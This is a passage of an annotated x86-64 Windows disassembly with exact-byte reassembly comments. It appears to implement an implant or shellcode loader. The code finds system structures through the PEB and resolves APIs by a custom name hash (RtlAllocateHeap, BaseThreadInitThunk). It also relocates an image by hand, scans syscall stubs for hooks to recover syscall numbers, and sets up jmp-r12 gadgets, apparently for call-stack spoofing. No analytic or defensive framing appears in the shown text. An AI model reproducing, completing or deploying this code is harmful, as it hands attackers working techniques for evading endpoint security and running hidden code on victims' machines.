00001704: 5f                         pop rdi
00001705: 5d                         pop rbp
00001706: c3                         ret
00001707: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001710: 45 31 c9                   xor r9d, r9d
00001713: 44 89 c8                   mov eax, r9d
00001716: c3                         ret
00001717: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001720: 44 0f b6 02                movzx r8d, byte ptr [rdx]
00001724: 31 f6                      xor esi, esi
00001726: 45 31 d2                   xor r10d, r10d
00001729: 49 89 e3                   mov r11, rsp
0000172c: 48 8d 5c 24 70             lea rbx, [rsp + 0x70]
00001731: 45 84 c0                   test r8b, r8b
00001734: 0f 85 39 fe ff ff          jne 0x1573
0000173a: e9 bf fe ff ff             jmp 0x15fe
0000173f: 90                         nop
00001740: 45 31 d2                   xor r10d, r10d
00001743: 45 85 c9                   test r9d, r9d
00001746: 0f 8f 49 fe ff ff          jg 0x1595
0000174c: 49 89 e3                   mov r11, rsp
0000174f: 90                         nop
00001750: 48 8d 5c 24 70             lea rbx, [rsp + 0x70]
00001755: e9 a4 fe ff ff             jmp 0x15fe
0000175a: 90                         nop
0000175b: 90                         nop
0000175c: 90                         nop
0000175d: 90                         nop
0000175e: 90                         nop
0000175f: 90                         nop
00001760: 8b 81 b4 00 00 00          mov eax, dword ptr [rcx + 0xb4]
00001766: 85 c0                      test eax, eax
00001768: 0f 84 82 00 00 00          je 0x17f0
0000176e: 53                         push rbx
0000176f: 4c 8b 02                   mov r8, qword ptr [rdx]
00001772: 48 89 d3                   mov rbx, rdx
00001775: 44 8b 99 b0 00 00 00       mov r11d, dword ptr [rcx + 0xb0]
0000177c: 4d 01 c3                   add r11, r8
0000177f: 41 8b 43 04                mov eax, dword ptr [r11 + 4]
00001783: 85 c0                      test eax, eax
00001785: 74 61                      je 0x17e8
00001787: 4c 89 c2                   mov rdx, r8
0000178a: 48 2b 51 30                sub rdx, qword ptr [rcx + 0x30]
0000178e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001790: 41 89 c2                   mov r10d, eax
00001793: 45 8b 0b                   mov r9d, dword ptr [r11]
00001796: 49 8d 43 08                lea rax, [r11 + 8]
0000179a: 49 8d 4a f8                lea rcx, [r10 - 8]
0000179e: 4d 01 c1                   add r9, r8
000017a1: 49 89 c8                   mov r8, rcx
000017a4: 49 83 e0 fe                and r8, 0xfffffffffffffffe
000017a8: 49 01 c0                   add r8, rax
000017ab: 48 d1 e9                   shr rcx, 1
000017ae: 74 22                      je 0x17d2
000017b0: 0f b6 48 01                movzx ecx, byte ptr [rax + 1]
000017b4: 83 e1 f0                   and ecx, 0xfffffff0
000017b7: 80 f9 a0                   cmp cl, 0xa0
000017ba: 75 0d                      jne 0x17c9
000017bc: 0f b7 08                   movzx ecx, word ptr [rax]
000017bf: 81 e1 ff 0f 00 00          and ecx, 0xfff
000017c5: 4a 01 14 09                add qword ptr [rcx + r9], rdx
000017c9: 48 83 c0 02                add rax, 2
000017cd: 4c 39 c0                   cmp rax, r8
000017d0: 75 de                      jne 0x17b0
000017d2: 4d 01 d3                   add r11, r10
000017d5: 41 8b 43 04                mov eax, dword ptr [r11 + 4]
000017d9: 85 c0                      test eax, eax
000017db: 74 0b                      je 0x17e8
000017dd: 4c 8b 03                   mov r8, qword ptr [rbx]
000017e0: eb ae                      jmp 0x1790
000017e2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000017e8: 5b                         pop rbx
000017e9: c3                         ret
000017ea: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000017f0: c3                         ret
000017f1: 90                         nop
000017f2: 90                         nop
000017f3: 90                         nop
000017f4: 90                         nop
000017f5: 90                         nop
000017f6: 90                         nop
000017f7: 90                         nop
000017f8: 90                         nop
000017f9: 90                         nop
000017fa: 90                         nop
000017fb: 90                         nop
000017fc: 90                         nop
000017fd: 90                         nop
000017fe: 90                         nop
000017ff: 90                         nop
00001800: 80 79 ff cc                cmp byte ptr [rcx - 1], 0xcc
00001804: 74 48                      je 0x184e
00001806: 45 85 c0                   test r8d, r8d
00001809: 74 1d                      je 0x1828
0000180b: 44 0f b6 41 03             movzx r8d, byte ptr [rcx + 3]
00001810: 44 0f b6 09                movzx r9d, byte ptr [rcx]
00001814: 41 80 f8 e9                cmp r8b, 0xe9
00001818: 74 06                      je 0x1820
0000181a: 41 80 f9 e9                cmp r9b, 0xe9
0000181e: 75 38                      jne 0x1858
00001820: 83 c2 01                   add edx, 1
00001823: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001828: 48 89 c8                   mov rax, rcx
0000182b: 44 0f b6 41 e3             movzx r8d, byte ptr [rcx - 0x1d]
00001830: 48 83 e9 20                sub rcx, 0x20
00001834: 44 0f b6 48 e0             movzx r9d, byte ptr [rax - 0x20]
00001839: 41 80 f8 e9                cmp r8b, 0xe9
0000183d: 74 06                      je 0x1845
0000183f: 41 80 f9 e9                cmp r9b, 0xe9
00001843: 75 13                      jne 0x1858
00001845: 83 c2 01                   add edx, 1
00001848: 80 78 df cc                cmp byte ptr [rax - 0x21], 0xcc
0000184c: 75 da                      jne 0x1828
0000184e: 31 c0                      xor eax, eax
00001850: c3                         ret
00001851: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001858: 31 c0                      xor eax, eax
0000185a: 41 80 f9 4c                cmp r9b, 0x4c
0000185e: 74 08                      je 0x1868
00001860: c3                         ret
00001861: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001868: 80 79 01 8b                cmp byte ptr [rcx + 1], 0x8b
0000186c: 75 f2                      jne 0x1860
0000186e: 80 79 02 d1                cmp byte ptr [rcx + 2], 0xd1
00001872: 75 da                      jne 0x184e
00001874: 41 80 f8 b8                cmp r8b, 0xb8
00001878: 75 d4                      jne 0x184e
0000187a: 80 79 06 00                cmp byte ptr [rcx + 6], 0
0000187e: 75 e0                      jne 0x1860
00001880: 0f b6 41 05                movzx eax, byte ptr [rcx + 5]
00001884: c1 e0 08                   shl eax, 8
00001887: 41 89 c0                   mov r8d, eax
0000188a: 0f b6 41 04                movzx eax, byte ptr [rcx + 4]
0000188e: 44 09 c0                   or eax, r8d
00001891: 01 d0                      add eax, edx
00001893: c3                         ret
00001894: 90                         nop
00001895: 90                         nop
00001896: 90                         nop
00001897: 90                         nop
00001898: 90                         nop
00001899: 90                         nop
0000189a: 90                         nop
0000189b: 90                         nop
0000189c: 90                         nop
0000189d: 90                         nop
0000189e: 90                         nop
0000189f: 90                         nop
; --- custom 32-bit API-name hash (case-sensitive export name) ---
000018a0: 0f b6 01                   movzx eax, byte ptr [rcx]
000018a3: 84 c0                      test al, al
000018a5: 74 49                      je 0x18f0
000018a7: 41 b8 10 00 00 00          mov r8d, 0x10
000018ad: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000018b0: 0f be d0                   movsx edx, al
000018b3: 48 83 c1 01                add rcx, 1
000018b7: 42 8d 04 02                lea eax, [rdx + r8]
000018bb: 89 c2                      mov edx, eax
000018bd: c1 ea 08                   shr edx, 8
000018c0: 01 d0                      add eax, edx
000018c2: 41 89 c0                   mov r8d, eax
000018c5: 41 c1 e0 07                shl r8d, 7
000018c9: 41 31 c0                   xor r8d, eax
000018cc: 0f b6 01                   movzx eax, byte ptr [rcx]
000018cf: 84 c0                      test al, al
000018d1: 75 dd                      jne 0x18b0
000018d3: 44 89 c0                   mov eax, r8d
000018d6: 83 f0 09                   xor eax, 9
000018d9: 41 01 c0                   add r8d, eax
000018dc: 44 89 c0                   mov eax, r8d
000018df: c1 e0 0d                   shl eax, 0xd
000018e2: 44 31 c0                   xor eax, r8d
000018e5: 41 89 c0                   mov r8d, eax
000018e8: 41 c1 e8 13                shr r8d, 0x13
000018ec: 44 01 c0                   add eax, r8d
000018ef: c3                         ret
000018f0: b8 29 20 05 00             mov eax, 0x52029
000018f5: c3                         ret
000018f6: 90                         nop
000018f7: 90                         nop
000018f8: 90                         nop
000018f9: 90                         nop
000018fa: 90                         nop
000018fb: 90                         nop
000018fc: 90                         nop
000018fd: 90                         nop
000018fe: 90                         nop
000018ff: 90                         nop
00001900: 56                         push rsi
00001901: 53                         push rbx
00001902: 89 d3                      mov ebx, edx
00001904: 48 83 ec 28                sub rsp, 0x28
00001908: 85 db                      test ebx, ebx
0000190a: 74 64                      je 0x1970
0000190c: 48 89 ce                   mov rsi, rcx
0000190f: e8 5c f9 ff ff             call 0x1270
00001914: 31 c9                      xor ecx, ecx
00001916: ba 97 ed 11 d8             mov edx, 0xd811ed97   ; API hash 0xd811ed97 -> RtlAllocateHeap
0000191b: 49 89 c0                   mov r8, rax
0000191e: e8 2d f6 ff ff             call 0xf50
00001923: 44 8d 43 01                lea r8d, [rbx + 1]
00001927: 65 48 8b 14 25 30 00 00 00 mov rdx, qword ptr gs:[0x30]
00001930: 48 8b 52 60                mov rdx, qword ptr [rdx + 0x60]
00001934: 48 8b 4a 30                mov rcx, qword ptr [rdx + 0x30]
00001938: ba 08 00 00 00             mov edx, 8
0000193d: ff d0                      call rax
0000193f: 48 85 f6                   test rsi, rsi
00001942: 74 1c                      je 0x1960
00001944: 48 85 c0                   test rax, rax
00001947: 74 27                      je 0x1970
00001949: 31 d2                      xor edx, edx
0000194b: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001950: 0f b6 0c 16                movzx ecx, byte ptr [rsi + rdx]
00001954: 88 0c 10                   mov byte ptr [rax + rdx], cl
00001957: 48 83 c2 01                add rdx, 1
0000195b: 48 39 d3                   cmp rbx, rdx
0000195e: 75 f0                      jne 0x1950
00001960: 48 83 c4 28                add rsp, 0x28
00001964: 5b                         pop rbx
00001965: 5e                         pop rsi
00001966: c3                         ret
00001967: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001970: 48 83 c4 28                add rsp, 0x28
00001974: 31 c0                      xor eax, eax
00001976: 5b                         pop rbx
00001977: 5e                         pop rsi
00001978: c3                         ret
00001979: 90                         nop
0000197a: 90                         nop
0000197b: 90                         nop
0000197c: 90                         nop
0000197d: 90                         nop
0000197e: 90                         nop
0000197f: 90                         nop
00001980: 48 83 ec 28                sub rsp, 0x28
00001984: 48 85 c9                   test rcx, rcx
00001987: 74 67                      je 0x19f0
00001989: e8 e2 12 00 00             call 0x2c70
0000198e: 01 c0                      add eax, eax
00001990: 83 e8 01                   sub eax, 1
00001993: 41 b8 10 00 00 00          mov r8d, 0x10
00001999: 4c 8d 4c 01 01             lea r9, [rcx + rax + 1]
0000199e: 66 90                      nop   ; GAS-encoding override (exact bytes)
000019a0: 0f b6 01                   movzx eax, byte ptr [rcx]
000019a3: 3c 60                      cmp al, 0x60
000019a5: 8d 50 e0                   lea edx, [rax - 0x20]
000019a8: 0f 47 c2                   cmova eax, edx
000019ab: 48 83 c1 01                add rcx, 1
000019af: 0f b6 d0                   movzx edx, al
000019b2: 42 8d 04 02                lea eax, [rdx + r8]
000019b6: 89 c2                      mov edx, eax
000019b8: c1 ea 08                   shr edx, 8
000019bb: 01 d0                      add eax, edx
000019bd: 41 89 c0                   mov r8d, eax
000019c0: 41 c1 e0 07                shl r8d, 7
000019c4: 41 31 c0                   xor r8d, eax
000019c7: 4c 39 c9                   cmp rcx, r9
000019ca: 75 d4                      jne 0x19a0
000019cc: 44 89 c0                   mov eax, r8d
000019cf: 48 83 c4 28                add rsp, 0x28
000019d3: 83 f0 09                   xor eax, 9
000019d6: 44 01 c0                   add eax, r8d
000019d9: 41 89 c0                   mov r8d, eax
000019dc: 41 c1 e0 0d                shl r8d, 0xd
000019e0: 44 31 c0                   xor eax, r8d
000019e3: 41 89 c0                   mov r8d, eax
000019e6: 41 c1 e8 13                shr r8d, 0x13
000019ea: 44 01 c0                   add eax, r8d
000019ed: c3                         ret
000019ee: 66 90                      nop   ; GAS-encoding override (exact bytes)
000019f0: 31 c0                      xor eax, eax
000019f2: eb 9c                      jmp 0x1990
000019f4: 90                         nop
000019f5: 90                         nop
000019f6: 90                         nop
000019f7: 90                         nop
000019f8: 90                         nop
000019f9: 90                         nop
000019fa: 90                         nop
000019fb: 90                         nop
000019fc: 90                         nop
000019fd: 90                         nop
000019fe: 90                         nop
000019ff: 90                         nop
00001a00: 41 55                      push r13
00001a02: b8 2b 00 00 00             mov eax, 0x2b
00001a07: 49 89 cd                   mov r13, rcx
00001a0a: 41 54                      push r12
00001a0c: 49 89 d4                   mov r12, rdx
00001a0f: 56                         push rsi
00001a10: 4c 89 e1                   mov rcx, r12
00001a13: 53                         push rbx
00001a14: 48 83 ec 38                sub rsp, 0x38
00001a18: 48 8d 54 24 2e             lea rdx, [rsp + 0x2e]
00001a1d: 66 89 44 24 2e             mov word ptr [rsp + 0x2e], ax
00001a22: e8 c9 11 00 00             call 0x2bf0
00001a27: 48 89 c3                   mov rbx, rax
00001a2a: 48 8d 48 03                lea rcx, [rax + 3]
00001a2e: e8 bd 10 00 00             call 0x2af0
00001a33: 44 29 e3                   sub ebx, r12d
00001a36: 41 c6 04 1c 00             mov byte ptr [r12 + rbx], 0
00001a3b: 4d 85 e4                   test r12, r12
00001a3e: 74 13                      je 0x1a53
00001a40: 4c 89 e2                   mov rdx, r12
00001a43: 4c 89 e9                   mov rcx, r13
00001a46: 48 89 c6                   mov rsi, rax
00001a49: e8 32 f2 ff ff             call 0xc80
00001a4e: 48 85 c0                   test rax, rax
00001a51: 75 0d                      jne 0x1a60
00001a53: 48 83 c4 38                add rsp, 0x38
00001a57: 31 c0                      xor eax, eax
00001a59: 5b                         pop rbx
00001a5a: 5e                         pop rsi
00001a5b: 41 5c                      pop r12
00001a5d: 41 5d                      pop r13
00001a5f: c3                         ret
00001a60: 48 83 c4 38                add rsp, 0x38
00001a64: 89 f6                      mov esi, esi
00001a66: 5b                         pop rbx
00001a67: 48 01 f0                   add rax, rsi
00001a6a: 5e                         pop rsi
00001a6b: 41 5c                      pop r12
00001a6d: 41 5d                      pop r13
00001a6f: c3                         ret
00001a70: 55                         push rbp
00001a71: 48 89 e5                   mov rbp, rsp
00001a74: 41 57                      push r15
00001a76: 49 89 cf                   mov r15, rcx
00001a79: 41 56                      push r14
00001a7b: 41 55                      push r13
00001a7d: 41 54                      push r12
00001a7f: 57                         push rdi
00001a80: 56                         push rsi
00001a81: 53                         push rbx
00001a82: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00001a86: 48 81 ec f0 00 00 00       sub rsp, 0xf0
00001a8d: 48 8b 4a 08                mov rcx, qword ptr [rdx + 8]
00001a91: 48 89 55 18                mov qword ptr [rbp + 0x18], rdx
00001a95: 4c 89 45 20                mov qword ptr [rbp + 0x20], r8
00001a99: 83 f9 0b                   cmp ecx, 0xb
00001a9c: 7f 33                      jg 0x1ad1
00001a9e: ba 0b 00 00 00             mov edx, 0xb
00001aa3: 4c 63 c1                   movsxd r8, ecx
00001aa6: 48 8b 45 18                mov rax, qword ptr [rbp + 0x18]
00001aaa: 48 8b 75 18                mov rsi, qword ptr [rbp + 0x18]
00001aae: 29 ca                      sub edx, ecx
00001ab0: 4c 01 c2                   add rdx, r8
00001ab3: 4a 8d 04 c0                lea rax, [rax + r8*8]
00001ab7: 48 8d 54 d6 08             lea rdx, [rsi + rdx*8 + 8]
00001abc: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001ac0: 48 c7 40 10 00 00 00 00    mov qword ptr [rax + 0x10], 0
00001ac8: 48 83 c0 08                add rax, 8
00001acc: 48 39 c2                   cmp rdx, rax
00001acf: 75 ef                      jne 0x1ac0
00001ad1: 48 8b 45 20                mov rax, qword ptr [rbp + 0x20]
00001ad5: 49 83 bf f0 00 00 00 00    cmp qword ptr [r15 + 0xf0], 0
00001add: c7 00 00 00 00 00          mov dword ptr [rax], 0
00001ae3: 0f 84 b7 04 00 00          je 0x1fa0
00001ae9: 49 83 bf f8 00 00 00 00    cmp qword ptr [r15 + 0xf8], 0
00001af1: 0f 84 c9 03 00 00          je 0x1ec0
00001af7: 49 8d 87 08 02 00 00       lea rax, [r15 + 0x208]
00001afe: 49 83 bf f0 01 00 00 00    cmp qword ptr [r15 + 0x1f0], 0
00001b06: 48 89 44 24 38             mov qword ptr [rsp + 0x38], rax
00001b0b: 0f 84 df 03 00 00          je 0x1ef0
00001b11: 49 8b 97 f0 00 00 00       mov rdx, qword ptr [r15 + 0xf0]
00001b18: be 08 00 00 00             mov esi, 8
00001b1d: 48 85 d2                   test rdx, rdx
00001b20: 74 0e                      je 0x1b30
00001b22: 4c 89 f9                   mov rcx, r15
00001b25: e8 86 f9 ff ff             call 0x14b0
00001b2a: 89 c6                      mov esi, eax
00001b2c: 48 83 c6 08                add rsi, 8
00001b30: 48 c7 44 24 48 08 00 00 00 mov qword ptr [rsp + 0x48], 8
00001b39: 49 8b 97 f8 00 00 00       mov rdx, qword ptr [r15 + 0xf8]
00001b40: 48 85 d2                   test rdx, rdx
00001b43: 74 14                      je 0x1b59
00001b45: 4c 89 f9                   mov rcx, r15
00001b48: e8 63 f9 ff ff             call 0x14b0
00001b4d: 41 89 c5                   mov r13d, eax
00001b50: 49 8d 45 08                lea rax, [r13 + 8]
00001b54: 48 89 44 24 48             mov qword ptr [rsp + 0x48], rax
00001b59: 48 c7 44 24 40 08 00 00 00 mov qword ptr [rsp + 0x40], 8
00001b62: 49 8b 97 08 02 00 00       mov rdx, qword ptr [r15 + 0x208]
00001b69: 48 85 d2                   test rdx, rdx
00001b6c: 74 14                      je 0x1b82
00001b6e: 4c 89 f9                   mov rcx, r15
00001b71: e8 3a f9 ff ff             call 0x14b0
00001b76: 41 89 c6                   mov r14d, eax
00001b79: 49 8d 46 08                lea rax, [r14 + 8]
00001b7d: 48 89 44 24 40             mov qword ptr [rsp + 0x40], rax
00001b82: 45 8b 97 18 02 00 00       mov r10d, dword ptr [r15 + 0x218]
00001b89: 48 03 74 24 48             add rsi, qword ptr [rsp + 0x48]
00001b8e: 48 03 74 24 40             add rsi, qword ptr [rsp + 0x40]
00001b93: 45 85 d2                   test r10d, r10d
00001b96: 7e 38                      jle 0x1bd0
00001b98: 31 db                      xor ebx, ebx
00001b9a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001ba0: 49 8b 94 df 20 02 00 00    mov rdx, qword ptr [r15 + rbx*8 + 0x220]
00001ba8: b8 08 00 00 00             mov eax, 8
00001bad: 48 85 d2                   test rdx, rdx
00001bb0: 74 0e                      je 0x1bc0
00001bb2: 4c 89 f9                   mov rcx, r15
00001bb5: e8 f6 f8 ff ff             call 0x14b0
00001bba: 89 c0                      mov eax, eax
00001bbc: 48 83 c0 08                add rax, 8
00001bc0: 48 01 c6                   add rsi, rax
00001bc3: 48 83 c3 01                add rbx, 1
00001bc7: 41 39 9f 18 02 00 00       cmp dword ptr [r15 + 0x218], ebx
00001bce: 7f d0                      jg 0x1ba0
00001bd0: 89 f2                      mov edx, esi
00001bd2: 31 c9                      xor ecx, ecx
00001bd4: e8 27 fd ff ff             call 0x1900
00001bd9: 45 8b 8f 18 02 00 00       mov r9d, dword ptr [r15 + 0x218]
00001be0: 49 89 c4                   mov r12, rax
00001be3: 48 89 c3                   mov rbx, rax
00001be6: 45 85 c9                   test r9d, r9d
00001be9: 74 5b                      je 0x1c46
00001beb: 7e 59                      jle 0x1c46
00001bed: 4d 8d af 20 02 00 00       lea r13, [r15 + 0x220]
00001bf4: 31 ff                      xor edi, edi
00001bf6: 31 db                      xor ebx, ebx
00001bf8: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001c00: 49 8b 55 00                mov rdx, qword ptr [r13]
00001c04: 41 be 08 00 00 00          mov r14d, 8
00001c0a: 48 85 d2                   test rdx, rdx
00001c0d: 74 0f                      je 0x1c1e
00001c0f: 4c 89 f9                   mov rcx, r15
00001c12: e8 99 f8 ff ff             call 0x14b0
00001c17: 41 89 c6                   mov r14d, eax
00001c1a: 49 83 c6 08                add r14, 8
00001c1e: 49 8d 0c 1c                lea rcx, [r12 + rbx]
00001c22: 4c 89 ea                   mov rdx, r13
00001c25: 41 b8 08 00 00 00          mov r8d, 8
00001c2b: 4c 01 f3                   add rbx, r14
00001c2e: e8 0d 0f 00 00             call 0x2b40
00001c33: 83 c7 01                   add edi, 1
00001c36: 49 83 c5 08                add r13, 8
00001c3a: 41 39 bf 18 02 00 00       cmp dword ptr [r15 + 0x218], edi
00001c41: 7f bd                      jg 0x1c00
00001c43: 4c 01 e3                   add rbx, r12
00001c46: 48 8b 54 24 38             mov rdx, qword ptr [rsp + 0x38]
00001c4b: 48 89 d9                   mov rcx, rbx
00001c4e: 41 b8 08 00 00 00          mov r8d, 8
00001c54: 4c 8d 74 24 70             lea r14, [rsp + 0x70]
00001c59: e8 e2 0e 00 00             call 0x2b40
00001c5e: 48 8b 7c 24 40             mov rdi, qword ptr [rsp + 0x40]
00001c63: 49 8d 97 f8 00 00 00       lea rdx, [r15 + 0xf8]
00001c6a: 41 b8 08 00 00 00          mov r8d, 8
00001c70: 48 8d 0c 3b                lea rcx, [rbx + rdi]
00001c74: e8 c7 0e 00 00             call 0x2b40
00001c79: 4c 8b 6c 24 48             mov r13, qword ptr [rsp + 0x48]
00001c7e: 49 8d 97 f0 00 00 00       lea rdx, [r15 + 0xf0]
00001c85: 41 b8 08 00 00 00          mov r8d, 8
00001c8b: 49 01 fd                   add r13, rdi
00001c8e: 48 8d 7c 24 58             lea rdi, [rsp + 0x58]
00001c93: 4a 8d 0c 2b                lea rcx, [rbx + r13]
00001c97: e8 a4 0e 00 00             call 0x2b40
00001c9c: b8 02 ff ff ff             mov eax, 0xffffff02
00001ca1: 48 89 7c 24 48             mov qword ptr [rsp + 0x48], rdi
00001ca6: 49 8b 9f 10 02 00 00       mov rbx, qword ptr [r15 + 0x210]
00001cad: 66 89 44 24 58             mov word ptr [rsp + 0x58], ax
00001cb2: 48 8d 44 24 5b             lea rax, [rsp + 0x5b]
00001cb7: 48 8d 7c 24 68             lea rdi, [rsp + 0x68]
00001cbc: ba 02 ff ff ff             mov edx, 0xffffff02
00001cc1: 48 89 84 24 98 00 00 00    mov qword ptr [rsp + 0x98], rax
00001cc9: 48 8d 44 24 5e             lea rax, [rsp + 0x5e]
00001cce: b9 02 ff ff ff             mov ecx, 0xffffff02
00001cd3: 49 89 f9                   mov r9, rdi
00001cd6: 41 b8 02 ff ff ff          mov r8d, 0xffffff02
00001cdc: 48 89 84 24 a0 00 00 00    mov qword ptr [rsp + 0xa0], rax
00001ce4: 48 8d 44 24 61             lea rax, [rsp + 0x61]
00001ce9: 48 89 df                   mov rdi, rbx
00001cec: 48 89 84 24 a8 00 00 00    mov qword ptr [rsp + 0xa8], rax
00001cf4: 48 8d 44 24 64             lea rax, [rsp + 0x64]
00001cf9: 48 89 84 24 b0 00 00 00    mov qword ptr [rsp + 0xb0], rax
00001d01: 49 8b 47 10                mov rax, qword ptr [r15 + 0x10]
00001d05: c6 44 24 5a e3             mov byte ptr [rsp + 0x5a], 0xe3
00001d0a: 48 89 44 24 78             mov qword ptr [rsp + 0x78], rax
00001d0f: 49 8b 47 08                mov rax, qword ptr [r15 + 8]
00001d13: 66 89 54 24 5b             mov word ptr [rsp + 0x5b], dx
00001d18: 48 89 84 24 80 00 00 00    mov qword ptr [rsp + 0x80], rax
00001d20: 49 8b 07                   mov rax, qword ptr [r15]
00001d23: c6 44 24 5d e5             mov byte ptr [rsp + 0x5d], 0xe5
00001d28: 48 89 84 24 88 00 00 00    mov qword ptr [rsp + 0x88], rax
00001d30: 48 8d 84 24 90 00 00 00    lea rax, [rsp + 0x90]
00001d38: 66 89 4c 24 5e             mov word ptr [rsp + 0x5e], cx
00001d3d: 48 89 c3                   mov rbx, rax
00001d40: c6 44 24 60 e7             mov byte ptr [rsp + 0x60], 0xe7
00001d45: 66 44 89 44 24 61          mov word ptr [rsp + 0x61], r8w
00001d4b: c6 44 24 63 e6             mov byte ptr [rsp + 0x63], 0xe6
00001d50: c7 44 24 64 03 41 ff e4    mov dword ptr [rsp + 0x64], 0xe4ff4103
00001d58: 48 c7 44 24 68 00 00 00 00 mov qword ptr [rsp + 0x68], 0
00001d61: 48 89 74 24 40             mov qword ptr [rsp + 0x40], rsi
00001d66: 48 85 ff                   test rdi, rdi
00001d69: 75 11                      jne 0x1d7c
00001d6b: 49 83 c6 08                add r14, 8
00001d6f: 4c 39 f3                   cmp rbx, r14
00001d72: 74 3c                      je 0x1db0
00001d74: 49 8b 3e                   mov rdi, qword ptr [r14]
00001d77: 48 85 ff                   test rdi, rdi
00001d7a: 74 ef                      je 0x1d6b
00001d7c: 48 8b 44 24 48             mov rax, qword ptr [rsp + 0x48]
00001d81: 45 31 ed                   xor r13d, r13d
00001d84: 44 0f b6 00                movzx r8d, byte ptr [rax]
00001d88: 48 8d 50 01                lea rdx, [rax + 1]
00001d8c: 48 89 f9                   mov rcx, rdi
00001d8f: e8 ec f2 ff ff             call 0x1080
00001d94: 48 8b 54 24 68             mov rdx, qword ptr [rsp + 0x68]
00001d99: 48 85 d2                   test rdx, rdx
00001d9c: 75 52                      jne 0x1df0
00001d9e: 49 83 c5 01                add r13, 1
00001da2: 49 83 fd 05                cmp r13, 5
00001da6: 74 c3                      je 0x1d6b
00001da8: 4a 8b 04 eb                mov rax, qword ptr [rbx + r13*8]
00001dac: eb d6                      jmp 0x1d84
00001dae: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001db0: 45 31 ed                   xor r13d, r13d
00001db3: 4d 85 e4                   test r12, r12
00001db6: 74 1d                      je 0x1dd5
00001db8: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00001dc1: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00001dc5: 4d 89 e0                   mov r8, r12
00001dc8: 31 d2                      xor edx, edx
00001dca: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00001dce: 41 ff 97 c8 00 00 00       call qword ptr [r15 + 0xc8]
00001dd5: 48 8d 65 c8                lea rsp, [rbp - 0x38]
00001dd9: 4c 89 e8                   mov rax, r13
00001ddc: 5b                         pop rbx
00001ddd: 5e                         pop rsi
00001dde: 5f                         pop rdi
00001ddf: 41 5c                      pop r12
00001de1: 41 5d                      pop r13
00001de3: 41 5e                      pop r14
00001de5: 41 5f                      pop r15
00001de7: 5d                         pop rbp
00001de8: c3                         ret
00001de9: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001df0: 48 8b 45 20                mov rax, qword ptr [rbp + 0x20]
00001df4: 4c 89 f9                   mov rcx, r15
00001df7: 4c 89 cf                   mov rdi, r9
00001dfa: 48 8b 74 24 40             mov rsi, qword ptr [rsp + 0x40]
00001dff: c7 00 01 00 00 00          mov dword ptr [rax], 1
00001e05: e8 a6 f6 ff ff             call 0x14b0
00001e0a: 31 c9                      xor ecx, ecx
00001e0c: 48 c7 84 24 c0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xc0], 0
00001e18: 48 c7 84 24 d8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xd8], 0
00001e24: 89 c3                      mov ebx, eax
00001e26: 49 63 c5                   movsxd rax, r13d
00001e29: 48 8d 54 1e 08             lea rdx, [rsi + rbx + 8]
00001e2e: 48 89 84 24 d0 00 00 00    mov qword ptr [rsp + 0xd0], rax
00001e36: 48 89 94 24 e0 00 00 00    mov qword ptr [rsp + 0xe0], rdx
00001e3e: 48 89 84 24 c8 00 00 00    mov qword ptr [rsp + 0xc8], rax
00001e46: e8 b5 fa ff ff             call 0x1900
00001e4b: 48 89 fa                   mov rdx, rdi
00001e4e: 41 b8 08 00 00 00          mov r8d, 8
00001e54: 48 89 c1                   mov rcx, rax
00001e57: 48 89 84 24 d8 00 00 00    mov qword ptr [rsp + 0xd8], rax
00001e5f: e8 dc 0c 00 00             call 0x2b40
00001e64: 48 8b 84 24 d8 00 00 00    mov rax, qword ptr [rsp + 0xd8]
00001e6c: 49 89 f0                   mov r8, rsi
00001e6f: 4c 89 e2                   mov rdx, r12
00001e72: 48 8d 4c 03 08             lea rcx, [rbx + rax + 8]
00001e77: e8 c4 0c 00 00             call 0x2b40
00001e7c: 48 8b 4d 18                mov rcx, qword ptr [rbp + 0x18]
00001e80: 48 8d 94 24 c0 00 00 00    lea rdx, [rsp + 0xc0]
00001e88: e8 fb e2 ff ff             call 0x188
00001e8d: 4c 8b 84 24 d8 00 00 00    mov r8, qword ptr [rsp + 0xd8]
00001e95: 31 d2                      xor edx, edx
00001e97: 49 89 c5                   mov r13, rax
00001e9a: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00001ea3: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00001ea7: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00001eab: 41 ff 97 c8 00 00 00       call qword ptr [r15 + 0xc8]
00001eb2: e9 fc fe ff ff             jmp 0x1db3
00001eb7: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001ec0: 4d 8b 47 08                mov r8, qword ptr [r15 + 8]
00001ec4: ba 6a 5c ad 97             mov edx, 0x97ad5c6a   ; API hash 0x97ad5c6a -> BaseThreadInitThunk
00001ec9: 4c 89 f9                   mov rcx, r15
00001ecc: e8 7f f0 ff ff             call 0xf50
